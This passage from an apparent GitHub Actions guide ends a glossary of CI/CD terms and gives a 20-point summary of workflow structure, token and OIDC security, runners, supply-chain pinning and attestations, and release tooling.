- **Ruleset** — repository/organization rules for branches, tags and pushes.
- **Runner** — machine executing jobs; GitHub-hosted or self-hosted.
- **Runner scale set** — an ARC group of autoscaling runners targeted by name.
- **SBOM** — Software Bill of Materials.
- **Script injection** — executing attacker-controlled text interpolated into a script.
- **Secret** — encrypted value, masked in logs.
- **SLSA** — framework for supply-chain build integrity levels.
- **Step** — single command or action within a job.
- **Variable (`vars`)** — non-secret configuration value.
- **Workflow** — YAML-defined automated process in `.github/workflows/`.
- **Workflow execution protections** — policies controlling which actors and events can trigger workflows.
- **zizmor** — security auditor for GitHub Actions workflows.

---

## 17. Key facts (summary for review)

1. A **workflow** (YAML in `.github/workflows/`) is triggered by **events**; it contains **jobs**; jobs contain **steps**; steps run commands or **actions**; jobs run on **runners**.
2. Jobs run **in parallel** on **separate fresh machines** unless ordered with `needs`; steps in a job run sequentially on one machine (or concurrently with `background`/`parallel` since 2026).
3. Actions come in three types: **JavaScript**, **Docker container** and **composite**.
4. Data moves via **step/job outputs** (small strings), **artifacts** (files between jobs) and **cache** (dependencies between runs).
5. `pull_request` runs fork code safely without secrets; `pull_request_target` runs with base-repo secrets and is the source of **pwn requests**; it is blocked by default in public repos from **2 December 2026**.
6. The **GITHUB_TOKEN** is short-lived and scoped by `permissions:`; events it creates do not trigger new workflow runs.
7. **OIDC** (`id-token: write`) exchanges a signed token for temporary cloud credentials; the cloud trust policy on claims such as `sub` is the security boundary.
8. **Environments** add protection rules (required reviewers, wait timers, branch restrictions), scoped secrets and deployment history.
9. **Reusable workflows** share jobs (`workflow_call`); **composite actions** share steps.
10. **Matrix** jobs can be static or **dynamic** via `fromJSON`; `fail-fast` and `max-parallel` control behavior.
11. **Concurrency** groups cancel outdated CI runs and serialize deployments.
12. **Pin actions to commit SHAs**; **workflow lockfiles** (GA October 2026, `.github/workflows/actions.lock`) pin actions and their transitive dependencies.
13. Never interpolate untrusted event data into `run:` scripts — use environment variables (**script injection**).
14. **Artifact attestations** (`actions/attest@v4`) sign provenance and SBOMs with Sigstore; verify with `gh attestation verify`.
15. **Build once, deploy the same digest** to staging and production.
16. **GitOps** with Argo CD: CI updates manifests in Git; the in-cluster agent pulls and applies; no cluster credentials in CI.
17. **ARC** runs ephemeral self-hosted runners as Kubernetes pods in **runner scale sets** targeted by `runs-on: <name>`.
18. Never attach **self-hosted runners** to public repositories; prefer **ephemeral** runners.
19. Public repositories get free standard hosted runners; hosted prices fell up to 39% in January 2026; the self-hosted platform fee was **postponed**.
20. **release-please** turns Conventional Commits into versioned releases and changelogs, including monorepos via a manifest.
